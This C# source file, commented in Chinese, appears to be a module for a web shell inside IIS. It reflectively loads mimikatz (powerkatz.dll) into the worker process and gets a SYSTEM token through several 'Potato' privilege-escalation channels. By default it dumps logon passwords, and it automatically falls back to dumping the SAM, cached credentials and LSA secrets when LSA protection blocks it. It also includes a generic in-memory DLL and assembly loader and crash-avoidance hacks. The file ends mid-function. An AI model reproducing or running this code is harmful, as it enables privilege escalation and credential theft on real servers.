// MimikatzInProc.dll -- 进程内反射加载 mimikatz (powerkatz.dll)
//
// 协议 (parameters):
//   action=start  起一个 8MB 栈的后台线程跑完整流程, 立即返回 [JOB] state=running
//   action=poll   返回 [JOB] state=running|done|failed elapsed=Ns + 任务目前全部输出
//   probe=1       轻量预检 (不进后台线程, 不触发强制认证)
//   无 action     同步执行 (仅自测用, 会占用当前请求线程)
//
// 为什么必须异步: 一次 HTTP 请求里跑完 GodPotato + sekurlsa 常常超过 IIS 的
// pingMaximumResponseTime (默认 90 秒)。工作进程超过这个时间不响应健康检查,
// IIS 会直接杀掉 w3wp —— 现象就是"跑完 mimikatz 之后整个会话全没了"。
// start / poll 让每个 HTTP 请求都是毫秒级, 宿主始终能响应健康检查。
//
// 另外三处保命措施:
//   1. 手工映射的 x64 镜像不在加载器链表里, RtlLookupFunctionEntry 找不到 .pdata,
//      代码里的 __try/__except 会全部失效, 一个异常就直接打死宿主进程。
//      映射完必须 RtlAddFunctionTable 显式注册异常表。
//   2. IAT 里的 ExitProcess 改指向 ExitThread 桩, CRT 的 exit()/abort() 只结束
//      工作线程, 不结束 w3wp。
//   3. 工作线程 8MB 栈, 避免 mimikatz 的深递归把请求线程默认栈压爆。
//
// 流程: GodPotato 强制认证 -> DuplicateTokenEx 缓存 SYSTEM 令牌 (每进程只做一次)
//       -> SetThreadToken + SeDebug -> 手工映射 powerkatz.dll -> 调导出
//       powershell_reflective_mimikatz(LPCWSTR) -> 读回输出 -> RevertToSelf。
//       零 CreateProcess。

using System;
using System.Collections;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace MimikatzInProc
{
    public class Run
    {
        private Hashtable parameters;
        private Hashtable sessionTable;

        // 映射后的镜像留在进程里 (不 DllMain(DETACH)/不 VirtualFree):
        // 卸载阶段的清理代码不可控, 一旦在 detach 阶段崩溃, 整个响应就丢了。
        // 同一 AppDomain 内复用同一份映射。
        private static readonly object MapLock = new object();
        private static IntPtr cachedImage = IntPtr.Zero;
        // DllMain 的第三个参数 lpvReserved: 真实加载器动态加载时传非 NULL 指针,
        // CRT 的 PROCESS_ATTACH 分支会解引用它; 传 NULL 会直接 AV。
        private static IntPtr dllMainReserved = IntPtr.Zero;

        // 第一个成功拿到的 SYSTEM 令牌会被复制并缓存, 后续执行不再走 GodPotato
        // 的 RPC Hook/管道 (反复 Hook 对一个活着的 w3wp 是不必要的风险)。
        private static IntPtr systemToken = IntPtr.Zero;
        private static IntPtr cachedRprnImage = IntPtr.Zero;
        private delegate IntPtr SpoolerTokenFn();

        // 任务状态: 整个模块实例在目标 AppDomain 内是常驻的 (include 后由 ctx 缓存),
        // 所以静态字段能在 start 与后续 poll 请求之间保持。
        private static readonly object JobLock = new object();
        private static Job currentJob = null;

        private sealed class Job
        {
            public readonly object Sync = new object();
            public readonly StringBuilder Log = new StringBuilder();
            public int State;                 // 0 running, 1 done, 2 failed
            public DateTime StartUtc;
            public string Id;
            public Thread Thread;
            public byte[] DllBytes;
            public Assembly GodPotato;
            public byte[] GodBytes;
            public Assembly Efs;
            public byte[] EfsBytes;
            public byte[] RprnBytes;
            public Assembly PrintNotify;
            public byte[] PrintNotifyBytes;
            public Assembly SweetPotato;
            public byte[] SweetPotatoBytes;
            public string Channel;
            public bool LsaFallback = true;
            public string Command;

            public void Execute()
            {
                Run.DoJob(this);
            }

            public void Append(string s)
            {
                if (s == null)
                {
                    return;
                }
                lock (Sync)
                {
                    Log.Append(s);
                }
            }

            public string Snapshot(out int state, out double elapsed)
            {
                lock (Sync)
                {
                    state = State;
                    elapsed = (DateTime.UtcNow - StartUtc).TotalSeconds;
                    return Log.ToString();
                }
            }

            public void Finish(int state, string tail)
            {
                lock (Sync)
                {
                    if (tail != null)
                    {
                        Log.Append(tail);
                    }
                    State = state;
                }
            }
        }

        public override bool Equals(object obj)
        {
            bool ok = false;
            if (obj != null && typeof(Hashtable).IsAssignableFrom(obj.GetType()))
            {
                parameters = (Hashtable)obj;
                try
                {
                    sessionTable = (Hashtable)parameters["sessionTable"];
                }
                catch (Exception)
                {
                    sessionTable = null;
                }
                ok = true;
            }
            return ok;
        }

        public override string ToString()
        {
            string text = null;
            try
            {
                if (parameters == null)
                {
                    text = GetType().FullName + " The initialization parameter procedure failed!";
                }
                else if (parameters["probe"] != null)
                {
                    parameters["result"] = Encoding.Default.GetBytes(Probe());
                }
                else
                {
                    string action = GetString("action");
                    if ("start".Equals(action))
                    {
                        parameters["result"] = Encoding.Default.GetBytes(StartJob());
                    }
                    else if ("poll".Equals(action))
                    {
                        parameters["result"] = Encoding.Default.GetBytes(PollJob());
                    }
                    else if ("loaddll".Equals(action))
                    {
                        parameters["result"] = Encoding.Default.GetBytes(LoadDll());
                    }
                    else
                    {
                        parameters["result"] = Encoding.Default.GetBytes(Execute());
                    }
                }
            }
            catch (Exception ex)
            {
                text = "[MimikatzInProc] " + ex.ToString();
            }
            finally
            {
                parameters = null;
                sessionTable = null;
            }
            return text == null ? "" : text;
        }

        // ------------------------------------------------------------------
        // 预检
        // ------------------------------------------------------------------

        private string Probe()
        {
            StringBuilder sb = new StringBuilder();
            sb.AppendLine("[*] MimikatzInProc 预检");
            sb.AppendLine("[*] 进程位数: " + (IntPtr.Size == 8 ? "x64" : "x86"));
            try
            {
                sb.AppendLine("[*] 当前用户: " + WindowsIdentity.GetCurrent().Name);
            }
            catch (Exception e)
            {
                sb.AppendLine("[!] 当前用户: " + RootMessage(e));
            }
            sb.AppendLine("[*] sessionTable: " + (sessionTable != null ? "ok" : "null"));
            bool god = sessionTable != null && sessionTable["GodPotato.Run"] is Assembly;
            sb.AppendLine("[*] GodPotato.Run: " + (god ? "loaded" : "missing"));
            bool efsAsm = sessionTable != null && sessionTable["SharpEfsPotato.Run"] is Assembly;
            sb.AppendLine("[*] SharpEfsPotato.Run: " + (efsAsm ? "loaded" : "missing"));
            sb.AppendLine("[*] SYSTEM 令牌: " + (systemToken != IntPtr.Zero ? "已缓存 (不再需要 GodPotato)" : "未缓存"));
            lock (JobLock)
            {
                if (currentJob == null)
                {
                    sb.AppendLine("[*] 任务: 无");
                }
                else
                {
                    int st;
                    double el;
                    currentJob.Snapshot(out st, out el);
                    sb.AppendLine("[*] 任务: " + (st == 0 ? "running" : (st == 1 ? "done" : "failed"))
                            + " " + (int)el + "s");
                }
            }
            byte[] inline = GetBytes("dll");
            if (inline != null && inline.Length > 0)
            {
                sb.AppendLine("[*] dll: inline " + inline.Length + " bytes");
            }
            else
            {
                string mem = GetString("memfile");
                byte[] memBytes = GetMemFile("memfile", false);
                sb.AppendLine("[*] dll: memfile " + (mem == null ? "(null)" : mem)
                        + " -> " + (memBytes == null ? "missing" : memBytes.Length + " bytes"));
            }
            if (!god)
            {
                byte[] godInline = GetBytes("godpotato");
                if (godInline != null && godInline.Length > 0)
                {
                    sb.AppendLine("[*] GodPotato: 内联 " + godInline.Length + " 字节 (由模块自己 Assembly.Load)");
                }
                else
                {
                    byte[] godMem = GetMemFile("godfile", false);
                    sb.AppendLine("[*] GodPotato: godfile " + (godMem == null ? "missing" : godMem.Length + " 字节"));
                }
            }
            if (!efsAsm)
            {
                byte[] efsMem = GetMemFile("efsfile", false);
                sb.AppendLine("[*] SharpEfsPotato: efsfile " + (efsMem == null ? "missing" : efsMem.Length + " 字节"));
            }
            string command = GetString("command");
            sb.AppendLine("[*] command: " + (command == null ? "(null)" : command));
            sb.AppendLine("[*] 导出: powershell_reflective_mimikatz (映射时解析)");
            return sb.ToString();
        }

        // ------------------------------------------------------------------
        // 参数
        // ------------------------------------------------------------------

        private string GetString(string key)
        {
            try
            {
                object o = parameters[key];
                if (o == null)
                {
                    return null;
                }
                return Encoding.Default.GetString((byte[])o);
            }
            catch (Exception)
            {
                return null;
            }
        }

        private byte[] GetBytes(string key)
        {
            try
            {
                object o = parameters[key];
                if (o == null)
                {
                    return null;
                }
                return (byte[])o;
            }
            catch (Exception)
            {
                return null;
            }
        }

        private byte[] GetMemFile(string memKey, bool consume)
        {
            try
            {
                string name = GetString(memKey);
                if (name == null || sessionTable == null)
                {
                    return null;
                }
                MemoryStream ms = sessionTable[name] as MemoryStream;
                if (ms == null)
                {
                    return null;
                }
                byte[] data = ms.ToArray();
                if (consume)
                {
                    sessionTable.Remove(name);
                }
                return data;
            }
            catch (Exception)
            {
                return null;
            }
        }

        // ------------------------------------------------------------------
        // 异步任务
        // ------------------------------------------------------------------

        /** 从当前请求的参数里取出 dll/命令; 失败时返回 null 并给出原因。 */
        private Job TryCreateJob(out string error)
        {
            error = null;
            string command = NormalizeCommand(GetString("command"));

            byte[] dllBytes = GetBytes("dll");
            if (dllBytes == null || dllBytes.Length == 0)
            {
                dllBytes = GetMemFile("memfile", true);
            }
            if (dllBytes == null || dllBytes.Length == 0)
            {
                error = "[!] mimikatz dll bytes missing (dll/memfile)";
                return null;
            }

            Job job = new Job();
            job.Id = Guid.NewGuid().ToString("N").Substring(0, 8);
            job.StartUtc = DateTime.UtcNow;
            job.Command = command;
            job.Channel = GetString("channel");
            string lsafb = GetString("lsafallback");
            job.LsaFallback = !("false".Equals(lsafb, StringComparison.OrdinalIgnoreCase) || "0".Equals(lsafb));
            job.DllBytes = dllBytes;
            if (sessionTable != null)
            {
                job.GodPotato = sessionTable["GodPotato.Run"] as Assembly;
                job.Efs = sessionTable["SharpEfsPotato.Run"] as Assembly;
            }
            if (job.Efs == null)
            {
                byte[] efsBytes = GetBytes("sharpsefs");
                if (efsBytes == null || efsBytes.Length == 0)
                {
                    efsBytes = GetMemFile("efsfile", true);
                }
                job.EfsBytes = efsBytes;
            }
            job.RprnBytes = GetMemFile("rprnfile", true);
            job.PrintNotifyBytes = GetMemFile("pnfile", true);
            job.SweetPotatoBytes = GetMemFile("sweetfile", true);
            // include 不一定是成功的（老会话的 ctx 掉了、AMSI 拦了、程序集加载抛异常……），
            // 所以额外带一份 GodPotato.dll 的原始字节：sessionTable 里没有就自己 Assembly.Load，
            // 失败时把真实异常打进任务日志，而不是只甩一句“模块未加载”。
            if (job.GodPotato == null)
            {
                byte[] godBytes = GetBytes("godpotato");
                if (godBytes == null || godBytes.Length == 0)
                {
                    godBytes = GetMemFile("godfile", true);
                }
                job.GodBytes = godBytes;
            }
            return job;
        }

        private string StartJob()
        {
            string error;
            Job job = TryCreateJob(out error);
            if (job == null)
            {
                return error;
            }

            lock (JobLock)
            {
                if (currentJob != null)
                {
                    int st;
                    double el;
                    currentJob.Snapshot(out st, out el);
                    if (st == 0 && currentJob.Thread != null && currentJob.Thread.IsAlive)
                    {
                        return "[JOB] state=busy\n[!] 上一个任务仍在运行 (" + (int)el
                                + "s)，请等它结束；同时跑两份 mimikatz 会互相踩全局输出缓冲。\n";
                    }
                    currentJob = null;
                }

                job.Append("[*] job " + job.Id + " started\n");
                Thread t = new Thread(new ThreadStart(job.Execute), 8 * 1024 * 1024);
                t.IsBackground = true;
                job.Thread = t;
                currentJob = job;
                t.Start();

                return "[JOB] state=running elapsed=0s job=" + job.Id + "\n" + SnapshotText(job);
            }
        }

        private string PollJob()
        {
            Job job;
            lock (JobLock)
            {
                job = currentJob;
            }
            if (job == null)
            {
                return "[JOB] state=missing\n"
                        + "[!] 目标端已经没有任何任务状态。\n"
                        + "    最常见的原因：worker 进程被回收/重启（内联执行把宿主带崩了），\n"
                        + "    AppDomain 里的会话表随之消失。请重新连接会话后重试，或改用「起进程注入」。\n";
            }

            int st;
            double el;
            string log = job.Snapshot(out st, out el);

            // 线程已经没了但状态还是 running —— 说明它被 ExitThread 结束或者在原生代码里
            // 崩掉了(但没有拖垮进程)。明确报出来, 不要让客户端一直转圈。
            if (st == 0 && job.Thread != null && !job.Thread.IsAlive && el > 3.0)
            {
                job.Finish(2, "[!] 工作线程已消失 (mimikatz 里调用了 ExitProcess/ExitThread，"
                        + "或原生代码抛出未处理异常)，宿主进程仍在。\n");
                log = job.Snapshot(out st, out el);
            }

            string stateText = st == 0 ? "running" : (st == 1 ? "done" : "failed");
            return "[JOB] state=" + stateText + " elapsed=" + (int)el + "s\n" + log;
        }

        private static string SnapshotText(Job job)
        {
            int st;
            double el;
            string log = job.Snapshot(out st, out el);
            string stateText = st == 0 ? "running" : (st == 1 ? "done" : "failed");
            return "[JOB] state=" + stateText + " elapsed=" + (int)el + "s\n" + log;
        }

        /** 自测路径：同步在当前线程跑一遍。 */
        private string Execute()
        {
            string error;
            Job job = TryCreateJob(out error);
            if (job == null)
            {
                return error;
            }
            DoJob(job);
            int st;
            double el;
            return job.Snapshot(out st, out el);
        }

        private static void DoJob(Job job)
        {
            job.Append("[*] 工作线程启动 (栈 8MB)\n");
            try
            {
                if (job.GodPotato == null && job.GodBytes != null && job.GodBytes.Length > 0)
                {
                    try
                    {
                        job.GodPotato = Assembly.Load(job.GodBytes);
                        job.Append("[*] GodPotato: 由内联字节加载成功 (" + job.GodBytes.Length + " 字节)\n");
                    }
                    catch (Exception le)
                    {
                        job.Append("[!] GodPotato 加载失败: " + le.GetType().Name + ": " + le.Message + "\n");
                    }
                }
                if (job.Efs == null && job.EfsBytes != null && job.EfsBytes.Length > 0)
                {
                    try
                    {
                        job.Efs = Assembly.Load(job.EfsBytes);
                        job.Append("[*] SharpEfsPotato: 由内联字节加载成功 (" + job.EfsBytes.Length + " 字节)\n");
                    }
                    catch (Exception le)
                    {
                        job.Append("[!] SharpEfsPotato 加载失败: " + le.GetType().Name + ": " + le.Message + "\n");
                    }
                }
                IntPtr token = EnsureSystemToken(job);
                if (token == IntPtr.Zero)
                {
                    job.Finish(2, "[!] 未取得 SYSTEM 令牌，mimikatz 没有执行\n");
                    return;
                }
                if (!SetThreadToken(IntPtr.Zero, token))
                {
                    job.Finish(2, "[!] SetThreadToken 失败: " + Marshal.GetLastWin32Error() + "\n");
                    return;
                }
                string command = job.Command;
                try
                {
                    bool protectedLsa;
                    string guard = LsaGuardStatus(job, out protectedLsa);
                    job.Append(guard);
                    if (protectedLsa && command != null
                            && command.IndexOf("sekurlsa::", StringComparison.OrdinalIgnoreCase) >= 0)
                    {
                        job.Append("[!] LSA 保护生效：sekurlsa 读 lsass 会被拒绝 (PPL/Credential Guard)\n");
                        if (job.LsaFallback)
                        {
                            command = command + " \"lsadump::sam\" \"lsadump::cache\" \"lsadump::secrets\"";
                            job.Append("[*] 已自动追加回退命令: lsadump::sam / lsadump::cache / lsadump::secrets\n");
                        }
                        else
                        {
                            job.Append("[!] 回退已关闭；可改用 lsadump::sam / lsadump::cache / lsadump::secrets，或先解除 PPL\n");
                        }
                    }
                    RunMapped(job, job.DllBytes, command);

                    // 事后回退：Win11 等环境下注册表/句柄检测可能判"未保护"，但 sekurlsa 实际
                    // 被系统拒绝 (Logon list / Handle on memory)。看到这些特征就自动补跑 lsadump。
                    if (job.LsaFallback && command != null
                            && command.IndexOf("sekurlsa::", StringComparison.OrdinalIgnoreCase) >= 0
                            && command.IndexOf("lsadump::", StringComparison.OrdinalIgnoreCase) < 0)
                    {
                        int st;
                        double el;
                        string log = job.Snapshot(out st, out el);
                        if (log.IndexOf("kuhl_m_sekurlsa_acquireLSA", StringComparison.Ordinal) >= 0
                                || log.IndexOf("Logon list", StringComparison.Ordinal) >= 0
                                || log.IndexOf("Handle on memory", StringComparison.Ordinal) >= 0)
                        {
                            job.Append("[!] sekurlsa 被 LSA 保护/系统限制拒绝，自动改跑 lsadump 回退\n");
                            RunMapped(job, job.DllBytes, "\"privilege::debug\" \"lsadump::sam\" \"lsadump::cache\" \"lsadump::secrets\"");
                        }
                    }
                }
                finally
                {
                    SetThreadToken(IntPtr.Zero, IntPtr.Zero);
                }
                job.Finish(1, null);
            }
            catch (Exception e)
            {
                job.Finish(2, "[!] " + RootMessage(e) + "\n");
            }
        }

        private static string NormalizeCommand(string command)
        {
            if (command == null || command.Trim().Length == 0)
            {
                return "\"privilege::debug\" \"sekurlsa::logonpasswords\"";
            }
            command = command.Trim();
            // 导出按命令行空格切分, 每个 argv 是一条完整命令; 没有引号时整体引起来,
            // 这样 "module::func /param:value" 不会被拆成两条命令。
            if (command.IndexOf('"') < 0)
            {
                command = "\"" + command + "\"";
            }
            return command;
        }

        // ------------------------------------------------------------------
        // SYSTEM 令牌 (每进程只取一次)
        // ------------------------------------------------------------------

        /// <summary>
        /// 进程内令牌来源：GodPotato (RPCSS-DCOM) -> SharpEfsPotato (EFSRPC)；
        /// 也可由 channel 参数强制单通道：god / efs / spooler / auto。
        /// </summary>
        private static IntPtr EnsureSystemToken(Job job)
        {
            if (systemToken != IntPtr.Zero)
            {
                job.Append("[*] 复用已缓存的 SYSTEM 令牌\n");
                return systemToken;
            }

            string ch = job.Channel == null ? "auto" : job.Channel;
            IntPtr token = IntPtr.Zero;
            if ("god".Equals(ch))
            {
                token = TryGodPotatoToken(job);
            }
            else if ("spooler".Equals(ch))
            {
                token = TrySpoolerNative(job);
                if (token == IntPtr.Zero)
                {
                    token = TryEfsToken(job, "GetSystemTokenSpooler");
                }
            }
            else if ("efs".Equals(ch))
            {
                token = TryEfsToken(job, "GetSystemTokenEfs");
            }
            else if ("printnotify".Equals(ch))
            {
                token = TryPrintNotifyToken(job);
            }
            else if ("sweetpotato".Equals(ch))
            {
                token = TrySweetPotatoToken(job);
            }
            else
            {
                token = TryGodPotatoToken(job);
                if (token == IntPtr.Zero)
                {
                    job.Append("[*] GodPotato 没有拿到令牌，改用 SharpEfsPotato (EFSRPC) 兜底\n");
                    token = TryEfsToken(job, "GetSystemToken");
                }
                if (token == IntPtr.Zero)
                {
                    job.Append("[*] EFS 没拿到令牌，改用 Spooler (MS-RPRN 复刻) 兜底\n");
                    token = TrySpoolerNative(job);
                }
                if (token == IntPtr.Zero)
                {
                    job.Append("[*] Spooler 没拿到令牌，改用 PrintNotify(DCOM) 兜底\n");
                    token = TryPrintNotifyToken(job);
                }
                if (token == IntPtr.Zero)
                {
                    job.Append("[*] PrintNotify 没拿到令牌，改用 SweetPotato 兜底\n");
                    token = TrySweetPotatoToken(job);
                }
            }
            if (token == IntPtr.Zero)
            {
                job.Append("[!] 没有拿到 SYSTEM 令牌 (通道: " + ch + ")\n");
                return IntPtr.Zero;
            }
            int tcbErr;
            if (EnablePrivilege(token, "SeTcbPrivilege", out tcbErr))
            {
                job.Append("[*] SeTcbPrivilege enabled (Win11 LSA 枚举需要)\n");
            }
            systemToken = token;
            job.Append("[*] SYSTEM 令牌已缓存: 0x" + token.ToInt64().ToString("x") + "\n");
            return token;
        }


        private static bool comSecDone = false;

        [DllImport("ole32.dll")]
        private static extern int CoInitializeEx(IntPtr pvReserved, uint dwCoInit);

        [DllImport("ole32.dll")]
        private static extern int CoCreateInstance(ref Guid rclsid, IntPtr pUnkOuter, uint dwClsContext, ref Guid riid, out IntPtr ppv);

        [DllImport("ole32.dll")]
        private static extern int CoInitializeSecurity(IntPtr pSecDesc, int cAuthSvc, IntPtr asAuthSvc,
                IntPtr pReserved1, uint dwAuthnLevel, uint dwImpLevel, IntPtr pAuthList,
                uint dwCapabilities, IntPtr pReserved3);

        private static void EnsureComSecurity()
        {
            if (comSecDone) return;
            comSecDone = true;
            // 0 = COINIT_MULTITHREADED; RPC_E_CHANGED_MODE 忽略（线程已 STA）
            try { CoInitializeEx(IntPtr.Zero, 0); } catch (Exception) { }
            // 2 = RPC_C_AUTHN_LEVEL_CONNECT, 3 = RPC_C_IMP_LEVEL_IMPERSONATE, 8 = EOAC_DYNAMIC_CLOAKING
            int hr = CoInitializeSecurity(IntPtr.Zero, -1, IntPtr.Zero, IntPtr.Zero, 2, 3, IntPtr.Zero, 8, IntPtr.Zero);
            // 0x80010119 = RPC_E_TOO_LATE: 进程已初始化过 COM 安全，沿用现有设置
            if (hr != 0 && hr != unchecked((int)0x80010119))
            {
                throw new InvalidOperationException("CoInitializeSecurity hr=0x" + hr.ToString("x"));
            }
        }

        /** PrintNotifyPotato: FakeIUnknown + IConnectionPoint 触发，GetSystemIdentity 直接给令牌（反射加载）。 */

        // ------------------------------------------------------------------
        // 反射 DLL 加载 (UI「反射 DLL」页)
        //   mode=native : PE 手工映射 -> DllMain(ATTACH) -> 可选调用导出(单字符串参/无参)
        //   mode=dotnet : Assembly.Load -> 入口点 或 Type.Method(可选一个字符串参数)
        // ------------------------------------------------------------------

        private delegate int NativeExportStr(IntPtr arg);
        private delegate int NativeExportVoid();
        private delegate IntPtr ReflectiveLoaderFn(IntPtr hinst, uint reason, IntPtr reserved);

        private string LoadDll()
        {
            StringBuilder sb = new StringBuilder();
            try
            {
                string mode = GetString("mode");
                string export = GetString("export");
                string arg = GetString("args");
                byte[] dll = GetMemFile("memfile", false);
                if (dll == null || dll.Length == 0)
                {
                    return "[!] DLL 字节为空 (memfile 缺失)";
                }
                sb.AppendLine("[*] DLL: " + dll.Length + " 字节, mode=" + (mode == null ? "native" : mode));
                if ("dotnet".Equals(mode))
                {
                    sb.Append(LoadDotNet(dll, export, arg));
                }
                else
                {
                    sb.Append(LoadNativeDll(dll, export, arg));
                }
            }
            catch (Exception e)
            {
                sb.AppendLine("[!] " + e.GetType().Name + ": " + RootMessage(e));
            }
            return sb.ToString();
        }

        private static string LoadNativeDll(byte[] dll, string export, string arg)
        {
            StringBuilder sb = new StringBuilder();
            Job log = new Job();
            log.StartUtc = DateTime.UtcNow;
            IntPtr image = MapImage(dll, log);
            if (image == IntPtr.Zero)
            {
                return "[!] PE 映射失败";
            }
            if (IntPtr.Size == 8)
            {
                RegisterExceptionTable(image, log);
            }
            IntPtr entry = EntryPoint(image);
            if (entry != IntPtr.Zero)
            {
                try
                {
                    if (dllMainReserved == IntPtr.Zero)
                    {
                        dllMainReserved = VirtualAlloc(IntPtr.Zero, new UIntPtr(64), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                    }
                    DllMainFn dm = (DllMainFn)Marshal.GetDelegateForFunctionPointer(entry, typeof(DllMainFn));
                    bool ok = dm(image, 1, dllMainReserved);
                    sb.AppendLine("[*] DllMain(ATTACH) = " + ok);
                }
                catch (Exception e)
                {
                    sb.AppendLine("[!] DllMain: " + RootMessage(e));
                }
            }
            sb.AppendLine("[*] image @ 0x" + image.ToInt64().ToString("x"));

            if (export != null && export.Length > 0)
            {
                IntPtr fn = FindExport(image, export);
                if (fn == IntPtr.Zero)
                {
                    sb.AppendLine("[!] 导出未找到: " + export);
                    return sb.ToString();
                }
                sb.AppendLine("[*] export " + export + " @ 0x" + fn.ToInt64().ToString("x"));
                try
                {
                    if ("ReflectiveLoader".Equals(export, StringComparison.OrdinalIgnoreCase))
                    {
                        ReflectiveLoaderFn rl = (ReflectiveLoaderFn)Marshal.GetDelegateForFunctionPointer(fn, typeof(ReflectiveLoaderFn));
                        IntPtr h = rl(IntPtr.Zero, 1, IntPtr.Zero);
                        sb.AppendLine("[*] ReflectiveLoader 返回 0x" + h.ToInt64().ToString("x"));
                    }
                    else if (arg != null && arg.Length > 0)
                    {
                        NativeExportStr f = (NativeExportStr)Marshal.GetDelegateForFunctionPointer(fn, typeof(NativeExportStr));
                        IntPtr pArg = Marshal.StringToHGlobalUni(arg);
                        try
                        {
                            int r = f(pArg);
                            sb.AppendLine("[*] " + export + "(arg) 返回 " + r);
                        }
                        finally
                        {
                            Marshal.FreeHGlobal(pArg);
                        }
                    }
                    else
                    {
                        NativeExportVoid f = (NativeExportVoid)Marshal.GetDelegateForFunctionPointer(fn, typeof(NativeExportVoid));
                        int r = f();
                        sb.AppendLine("[*] " + export + "() 返回 " + r);
                    }
                }
                catch (Exception e)
                {
                    sb.AppendLine("[!] 调用导出: " + RootMessage(e));
                }
            }
            return sb.ToString();
        }

        private static string LoadDotNet(byte[] dll, string export, string arg)
        {
            StringBuilder sb = new StringBuilder();
            TextWriter oldOut = Console.Out;
            StringWriter capture = new StringWriter();
            try
            {
                Assembly asm = Assembly.Load(dll);
                sb.AppendLine("[*] Assembly.Load OK: " + asm.FullName);
                Console.SetOut(capture);
                if (export == null || export.Length == 0)
                {
                    MethodInfo ep = asm.EntryPoint;
                    if (ep != null)
                    {
                        object[] p = null;
                        ParameterInfo[] ps = ep.GetParameters();
                        if (ps.Length == 1 && ps[0].ParameterType == typeof(string[]))
                        {
                            p = new object[] { arg == null ? new string[0] : new string[] { arg } };
                        }
                        object r = ep.Invoke(null, p);
                        sb.AppendLine("[*] 入口点 " + ep.Name + " 返回: " + (r == null ? "(null)" : r.ToString()));
                    }
                    else
                    {
                        sb.AppendLine("[!] 没有入口点；请填写「类型.方法」");
                    }
                }
                else
                {
                    int dot = export.LastIndexOf('.');
                    if (dot <= 0)
                    {
                        sb.AppendLine("[!] .NET 模式需要「命名空间.类型.方法」格式");
                    }
                    else
                    {
                        string typeName = export.Substring(0, dot);
                        string methodName = export.Substring(dot + 1);
                        Type t = asm.GetType(typeName, false);
                        if (t == null)
                        {
                            sb.AppendLine("[!] 类型未找到: " + typeName);
                        }
                        else
                        {
                            MethodInfo mi = t.GetMethod(methodName,
                                    BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Static | BindingFlags.Instance);
                            if (mi == null)
                            {
                                sb.AppendLine("[!] 方法未找到: " + methodName);
                            }
                            else
                            {
                                object target = null;
                                if (!mi.IsStatic)
                                {
                                    target = Activator.CreateInstance(t);
                                }
                                object[] p = null;
                                ParameterInfo[] ps = mi.GetParameters();
                                if (ps.Length == 1)
                                {
                                    p = new object[] { arg };
                                }
                                else if (ps.Length > 1)
                                {
                                    sb.AppendLine("[!] 只支持 0/1 参数的方法");
                                }
                                object r = mi.Invoke(target, p);
                                sb.AppendLine("[*] " + typeName + "." + methodName + " 返回: "
                                        + (r == null ? "(null)" : r.ToString()));
                            }
                        }
                    }
                }
            }
            catch (Exception e)
            {
                sb.AppendLine("[!] .NET: " + RootMessage(e));
            }
            finally
            {
                Console.SetOut(oldOut);
            }
            string text = capture.ToString();
            if (text.Length > 0)
            {
                sb.AppendLine("[*] 控制台输出:");
                sb.Append(text);
            }
            return sb.ToString();
        }

        private static IntPtr TryPrintNotifyToken(Job job)
        {
            try
            {
                if (job.PrintNotify == null && job.PrintNotifyBytes != null && job.PrintNotifyBytes.Length > 0)
                {
                    job.PrintNotify = Assembly.Load(job.PrintNotifyBytes);
                }
                if (job.PrintNotify == null)
                {
                    job.Append("[!] PrintNotifyPotato 模块不可用\n");
                    return IntPtr.Zero;
                }
                EnsureComSecurity();
                Type fakeT = job.PrintNotify.GetType("PrintNotifyPotato.FakeIUnknown", true);
                StringBuilder sb = new StringBuilder();
                object fake = Activator.CreateInstance(fakeT, new object[] { sb, "cmd /c whoami", new byte[0] });
                IntPtr pUnk = (IntPtr)fakeT.GetMethod("CreatePointerMoniker").Invoke(fake, null);

                Guid clsid = new Guid("854A20FB-2D44-457D-992F-EF13785D2B51");
                Guid iidUnknown = new Guid("00000000-0000-0000-C000-000000000046");
                IntPtr pCom;
                int hr = CoCreateInstance(ref clsid, IntPtr.Zero, 4 /*CLSCTX_LOCAL_SERVER*/, ref iidUnknown, out pCom);
                if (hr != 0)
                {
                    job.Append("[!] PrintNotify CoCreateInstance hr=0x" + hr.ToString("x") + "\n");
                    return IntPtr.Zero;
                }
                Guid iidCpc = typeof(System.Runtime.InteropServices.ComTypes.IConnectionPointContainer).GUID;
                IntPtr pCpc;
                hr = Marshal.QueryInterface(pCom, ref iidCpc, out pCpc);
                Marshal.Release(pCom);
                if (hr != 0)
                {
                    job.Append("[!] PrintNotify QI(IConnectionPointContainer) hr=0x" + hr.ToString("x") + "\n");
                    return IntPtr.Zero;
                }
                System.Runtime.InteropServices.ComTypes.IConnectionPointContainer cpc =
                        (System.Runtime.InteropServices.ComTypes.IConnectionPointContainer)
                        Marshal.GetTypedObjectForIUnknown(pCpc, typeof(System.Runtime.InteropServices.ComTypes.IConnectionPointContainer));
                System.Runtime.InteropServices.ComTypes.IEnumConnectionPoints en;
                cpc.EnumConnectionPoints(out en);
                System.Runtime.InteropServices.ComTypes.IConnectionPoint[] cps =
                        new System.Runtime.InteropServices.ComTypes.IConnectionPoint[1];
                IntPtr pFetched = Marshal.AllocHGlobal(4);
                en.Next(1, cps, pFetched);
                int fetched = Marshal.ReadInt32(pFetched);
                Marshal.FreeHGlobal(pFetched);
                if (fetched < 1 || cps[0] == null)
                {
                    job.Append("[!] PrintNotify: no connection point\n");
                    return IntPtr.Zero;
                }
                int cookie;
                cps[0].Advise(Marshal.GetObjectForIUnknown(pUnk), out cookie);
                try
                {
                    cps[0].Unadvise(cookie);
                }
                catch (Exception)
                {
                }
                WindowsIdentity wid = fakeT.GetMethod("GetSystemIdentity").Invoke(fake, null) as WindowsIdentity;
                if (wid == null)
                {
                    job.Append("[!] PrintNotify: 没有拿到 SYSTEM 身份\n");
                    return IntPtr.Zero;
                }
                IntPtr dup;
                if (!DuplicateTokenEx(wid.Token, TOKEN_ALL_ACCESS, IntPtr.Zero,
                        SECURITY_IMPERSONATION, TOKEN_IMPERSONATION, out dup))
                {
                    job.Append("[!] PrintNotify DuplicateTokenEx 失败: " + Marshal.GetLastWin32Error() + "\n");
                    return IntPtr.Zero;
                }
                int lastError;
                EnablePrivilege(dup, "SeDebugPrivilege", out lastError);
                job.Append("[*] PrintNotify(DCOM) 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
                return dup;
            }
            catch (Exception e)
            {
                job.Append("[!] PrintNotify: " + RootMessage(e) + "\n");
                return IntPtr.Zero;
            }
        }

        /** SweetPotato: PotatoAPI.TriggerDCOM() 后直接取 Token（DCOM 失败再试 BITS/WinRM 模式）。 */
        private static IntPtr TrySweetPotatoToken(Job job)
        {
            try
            {
